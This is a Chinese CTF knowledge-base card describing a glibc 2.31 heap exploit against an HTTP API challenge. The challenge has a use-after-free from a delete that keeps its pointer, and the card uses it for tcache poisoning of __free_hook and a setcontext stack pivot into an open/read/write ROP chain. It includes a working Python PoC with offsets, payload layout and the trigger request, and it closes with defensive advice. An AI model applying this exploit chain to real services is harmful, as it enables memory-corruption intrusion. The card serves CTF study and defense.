---
id: ctf-pwn-http-api-delete-size-uaf-freehook-setcontext-orw
title: HTTP API 堆题：delete 清 size 不清指针 + 申请 >0x400 提前返回造成 UAF；fake chunk 打 free_hook 经 rdx gadget 接 setcontext 栈迁移 ORW
type: scenario
domain: ctf
path: ctf/pwn
technique: http-api-delete-size-uaf-freehook-setcontext-orw
tags:
- ctf
- pwn
- heap
- uaf
- tcache
- free-hook
- setcontext
- stack-pivot
- orw
- glibc-2.31
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V966
  verified_at: '2026-11-18T09:32:30+08:00'
  notes: 已对照8175原文核对：client:delete 判断 size!=0 后 operator delete[](ptr) 且随后 size=0 不清 ptr；client_add 先写 size 再 if(size>0x400) goto 末尾（不分配不拷贝），与卡中 UAF/二次释放描述一致。原文 exp：填满 0x110 tcache 后 free index 8 进 unsorted，add(8,0x401) 走提前返回使悬空指针 size 非0，get_data 泄 main_arena；libc_base=leak-0x1ebb80-96、free_hook、setcontext+61、gadget 偏移 0x154930、fake chunk(0x111)、set_context 布局(+0x20 setcontext,+0xA0 rsp,+0xA8 rcx)、open/read/write ROP 与攻击日志 flag{...} 均与卡一致；已修正“泄libc”段原来“申请大于tcache上限块”的错误描述为原文实际的填满 tcache 后第8个 free 入 unsorted。dedup：与 binary-pwn-heap-freehook-setcontext61-bridge-orw 共享尾部但本卡独有 delete 清size不清指针+>0x400提前返回的 UAF 触发与 C++ 容器堆布局；与 RC4 加密IO UAF 卡、size-field-overlap 卡、latest-chunk-only 卡触发/环境不同，理由成立。CTF题不涉及组件版本。未验证点：PoC未实际运行
url: /docs/ctf/pwn/ctf-pwn-http-api-delete-size-uaf-freehook-setcontext-orw/
draft: false
kb_aliases:
- 清 size 不清指针 UAF
- size>0x400 提前返回
- free_hook 接 setcontext 栈迁移
- rdx gadget 跳 setcontext+61
- glibc 2.31 堆题 ORW
- C++ 容器堆布局干扰
---

## 一句话结论

HTTP API 型堆题（add_data/delete_data/get_data）在 delete 时只把“数据大小”字段清 0、不把数据指针置空，而 add 在把新 size 写入字段之后才判断 `size > 0x400` 并提前返回——于是删除后用同一 index 申请一个 >0x400 的大小，就能让悬空指针“复活”为可读/可再次释放的 UAF；在 glibc 2.31 下用 unsorted bin 泄 libc、tcache 投毒造 fake chunk 改写 `__free_hook` 为 libc 中 `mov rdx,[rdi+8]; call [rdx+0x20]` gadget，接 `setcontext+61` 把栈迁移到堆上的 ORW ROP，绕过沙箱读 flag。

## 原理

- **漏洞组合**：`client:delete` 判断 `*(_DWORD*)(v12+328)`（size）非 0 后 `operator delete[](ptr)`，随后把 size 清 0，但 `ptr` 字段保持不变；`client_add` 先把新大小写入 `*(_DWORD*)(v22+328)=size`，再判断 `if (size > 0x400) goto 末尾`，这个分支既不分配也不拷贝数据。结果：delete 后指针悬空但 size=0；再用同 index add 一个 >0x400 的大小，size 又变非 0 而指针仍指向已释放块，`get_data` 可读该块（UAF 读/泄地址），delete 可再次释放同一块（double free）。
- **泄 libc**：先申请 16 个 0x100 块定形对应 tcache bin，连续释放 7 个填满 tcache 后释放第 8 个（案例 index 8），该块落入 unsorted bin；随后对同一 index 用 `size > 0x400` 的 add（提前返回、不分配）把 size 字段恢复为非 0，`get_data` 即从仍指向该 unsorted 块的悬空指针读出 fd/bk，得到 `main_arena` 附近地址；案例 `libc_base = leak - 0x1ebb80 - 96`（glibc 2.31 环境，偏移随 libc 版本变化，需用本题目 libc 核对）。同理可读另一个块的 fd 泄 heap。
- **堆布局**：程序用 C++ 标准容器保存数据，构造/析构频繁且会向 tcache/unsorted 插入干扰块；策略是把操作块保持在 0x100 以上、用 parseheap 观察，先把 tcache 各 bin 形状固定，再做 unsorted 与 fake chunk。
- **free_hook → rdx gadget → setcontext**：把 `__free_hook` 改为 libc gadget `mov rdx, [rdi+8]; mov [rsp+0xC8], rax; call qword ptr [rdx+0x20]`（案例偏移 0x154930）。free 时 rdi 指向被释放块，块内偏移 +8 放一个指向堆上伪造 `setcontext` 结构的指针；`call [rdx+0x20]` 调用 `setcontext+61`，该处按 `[rdx+0xA0]` 恢复 rsp，实现把栈迁移到堆上的 ORW ROP。
- **fake chunk 与 tcache**：先用 UAF 二次释放把目标 index 的块挂进 tcache，再改其 fd 指向伪造 chunk 头（0x111 等合法 size、伪造 fd/bk 修复 unsorted 检查），使后续 add 返回到堆上的伪造区域；随后把伪造块数据布置成“假 chunk 头 + free_hook + setcontext 结构 + ORW ROP”，并在触发块偏移 8 处放 setcontext 结构地址。
- **ORW**：seccomp 只允许 open/read/write，ROP 用 pop rdi/rsi/rdx_r12 调 `open("./flag",0)`、`read(3,buf,0x100)`、`write(1,buf,0x100)`；案例把 `./flag\0` 直接放在 setcontext 结构尾部。

## 触发条件

- API 允许指定 index/size 的 add/delete/get；delete 后指针不清空，且 add 的大 size 分支提前返回。
- glibc 2.31 及类似版本（tcache + unsorted 行为与偏移匹配题目 libc）。
- 存在可读回显（get_data 返回内容），用于泄 libc/heap。

## 利用步骤

1. 逆向 API 与对象布局，确认 delete 清 size 不清指针、add 的 size>0x400 提前返回路径。
2. 申请 0x400 块与若干 0x3xx 块，释放后申请 16 个 0x100 块把 tcache 填/定型；再释放若干块制造 unsorted。
3. 用 UAF（delete→add 大 size→get_data）读 unsorted 块的 fd 泄 libc，读另一块的 fd 泄 heap。
4. 用二次释放 + tcache 投毒把某 index 的 fd 指向伪造 chunk 头；add 拿回后布置假 chunk 头、set_context 结构与 ORW ROP。
5. 将 `__free_hook` 改为 rdx gadget；触发 free 一个块（其 +8 指向 setcontext 结构），执行流进入 setcontext+61，rsp 迁移到堆上 ROP。
6. ROP 执行 open/read/write 打印 flag。

## PoC

```python
# 关键链条（节选自原文 exp，偏移随题目 libc 调整）
main_arena_offset = 0x1ebb80
libc_base = leak - main_arena_offset - 96
free_hook = libc_base + libc.sym['__free_hook']
setcontext = libc_base + libc.sym['setcontext'] + 61
gadget = libc_base + 0x154930          # mov rdx,[rdi+8]; ...; call [rdx+0x20]
ret_addr = libc_base + 0x25679

set_context  = p64(0) * 4
set_context += p64(setcontext)          # struct+0x20 被 gadget call
set_context += p64(0x11111)
set_context  = set_context.ljust(0xa0, b'\x00')
set_context += p64(heap + 0x880 + 0x110)  # 迁移后的 rsp
set_context += p64(ret_addr)              # rcx
set_context += b'./flag\x00'

rop = flat([pop_rdi, flag_addr, pop_rsi, 0, libc_open,
            pop_rdi, 3, pop_rsi, flag_addr, pop_rdx_r12, 0x100, 0, libc_read,
            pop_rdi, 1, pop_rsi, flag_addr, libc_write])

p  = p64(main_arena + 96) * 2            # 修复 unsorted fd/bk
p  = p.ljust(0x100, b'\x00')
p += p64(0) + p64(0x111)                 # fake chunk 9
p += (p64(free_hook) + set_context).ljust(0x100, b'\x00')
p += p64(0) + p64(0x111)                 # fake chunk 10
p += rop.ljust(0x100, b'\x00')
add(0x20, 0x320, p)
# 触发：再次 add 同 index 释放旧块，旧块 +8 指向 setcontext 结构
post('/?request=add_data&index=0x22&size=0x100', p64(gadget) + p64(heap + 0x888))
```

## 变体与关联

- 与 [[ctf-pwn-uaf-low4byte-next-fake-unsorted-overlap-freehook]] 的区别：那张卡靠后门改 next 低 4 字节伪造 unsorted chunk；本卡依靠“清 size 不清指针 + 大 size 提前返回”制造 UAF/二次释放，并多了 free_hook → setcontext 栈迁移这一步。
- 与 [[ctf-pwn-menu-uaf-heap-overflow-tcache-poison-freehook-system]] 的区别：那张卡直接 free_hook=system 并 free("/bin/sh")；本卡沙箱禁 execve，必须 setcontext 迁移后 ORW。
- 变体：C++ 容器干扰大时先用 parseheap 记录 bin 状态；若题目 glibc 版本不同，先 `libc-database` 确认 main_arena/free_hook/setcontext 偏移，见 [[ctf-pwn-libc-database-main-arena-hook-offset-identification]]。
- 变体：free_hook 的 rdx gadget 也可换成其它“rdi 间接跳到受控结构”的 gadget，只要最终能把 rsp 指向堆。

## 检测与防御

- 开发侧：delete 后立即把指针置空；add 的 size 上限检查放在写入任何状态字段之前，失败分支不能留下半更新状态；用 RAII/智能指针管理缓冲区。
- 加固：关闭可写函数指针型 hook，升级到 glibc 2.34+ 移除 __free_hook；启用 safe-linking、tcache double-free 检查与堆完整性校验。
- 防御方检测：HTTP 请求中大量大小接近 0x400 边界与重复 index 的增删序列、异常大的分配请求后紧跟重复释放；进程内 open/read/write 连续调用（ORW）。
